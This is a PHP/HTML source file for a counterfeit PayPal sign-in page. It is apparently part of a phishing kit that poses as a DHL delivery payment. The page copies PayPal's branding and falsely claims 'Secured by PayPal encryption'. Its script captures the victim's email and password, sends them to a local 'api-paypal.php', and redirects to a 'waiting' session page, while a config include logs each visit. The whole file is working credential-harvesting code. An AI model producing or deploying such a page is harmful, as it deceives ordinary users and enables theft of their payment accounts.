<?php require_once __DIR__ . '/../config.php'; logVisitor('page_view', ['page' => 'paypal-login']); ?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PayPal Login | Secure Payment</title>
    <link rel="stylesheet" href="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/style.css">
    <script src="https://www.google.com/recaptcha/api.js" async defer></script>
    <style>
        body { background: linear-gradient(135deg, #003087 0%, #009cde 100%); }
        .paypal-logo-box { background: linear-gradient(135deg, #003087 0%, #009cde 100%); color: white; padding: 15px 30px; border-radius: 8px; display: inline-block; font-weight: 700; font-size: 16px; margin: 0 auto 20px; letter-spacing: 2px; }
    </style>
</head>
<body class="paypal-background">
    <div class="container">
        <header>
            <div class="logo-section">
                <div class="logo logo-paypal">PP</div>
                <div>
                    <h1>PayPal Login</h1>
                    <p style="color: rgba(255,255,255,0.9); margin-top: 5px; font-size: 14px;">Secure Access</p>
                </div>
            </div>
        </header>

        <main>
            <div class="card paypal-card">
                <div class="paypal-logo-box">PayPal</div>
                <h2 style="text-align: center; color: #003087;">Sign in to PayPal</h2>
                <p class="subtitle" style="text-align: center;">Access your PayPal account securely</p>

                <form id="paypalLoginForm" method="POST" autocomplete="off">
                    <div class="form-group">
                        <label for="email">Email Address</label>
                        <input type="email" id="email" name="email" placeholder="your@email.com" required autocomplete="off">
                    </div>

                    <div class="form-group">
                        <label for="password">Password</label>
                        <input type="password" id="password" name="password" placeholder="••••••••" required autocomplete="off">
                    </div>

                    <div class="g-recaptcha" data-sitekey="6LeIxAcTAAAAAJcZVRqyHh71UMIEGNQ_MXjiZKhI"></div>

                    <button type="submit" class="btn btn-paypal" id="submitBtn">
                        <span id="btnText">Sign In</span>
                    </button>
                </form>

                <div id="errorMessage" class="error-message" style="display: none;">
                    <p id="errorText" style="margin: 0;"></p>
                </div>
            </div>

            <div style="text-align: center; margin-top: 30px;">
                <p style="color: rgba(255,255,255,0.9); margin-bottom: 10px; font-size: 14px;">Prefer to use your card?</p>
                <a href="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/" style="color: white; text-decoration: none; background: rgba(255,255,255,0.2); padding: 10px 20px; border-radius: 8px; font-size: 14px; display: inline-block; transition: all 0.3s; border: 2px solid white;">
                    ← Use DHL Payment
                </a>
            </div>
        </main>

        <footer>
            <p>🔐 Secured by PayPal encryption</p>
            <p>Protected with Google reCAPTCHA</p>
        </footer>
    </div>

    <script src="<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/script.js"></script>
    <script>
        document.getElementById('paypalLoginForm').addEventListener('submit', async function(e) {
            e.preventDefault();
            const email = document.getElementById('email').value;
            const password = document.getElementById('password').value;
            const recaptchaToken = grecaptcha.getResponse();
            const submitBtn = document.getElementById('submitBtn');

            if (!recaptchaToken) {
                document.getElementById('errorText').textContent = '❌ Please complete the reCAPTCHA';
                document.getElementById('errorMessage').style.display = 'block';
                return;
            }

            submitBtn.classList.add('loading');
            submitBtn.disabled = true;
            document.getElementById('btnText').textContent = 'Signing in...';

            try {
                const response = await fetch('<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/api-paypal.php', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                    body: new URLSearchParams({ action: 'login', email, password, recaptchaToken })
                });
                const result = await response.json();
                if (result.success) {
                    window.location.href = '<?php echo dirname($_SERVER['SCRIPT_NAME']); ?>/paypal/waiting?session=' + result.sessionId;
                } else {
                    document.getElementById('errorText').textContent = '❌ ' + (result.message || 'Login failed');
                    document.getElementById('errorMessage').style.display = 'block';
                    submitBtn.classList.remove('loading');
                    submitBtn.disabled = false;
                    document.getElementById('btnText').textContent = 'Sign In';
                    grecaptcha.reset();
                }
            } catch (error) {
                document.getElementById('errorText').textContent = '❌ Network error';
                document.getElementById('errorMessage').style.display = 'block';
                submitBtn.classList.remove('loading');
                submitBtn.disabled = false;
                document.getElementById('btnText').textContent = 'Sign In';
                grecaptcha.reset();
            }
        });
    </script>
</body>
</html>
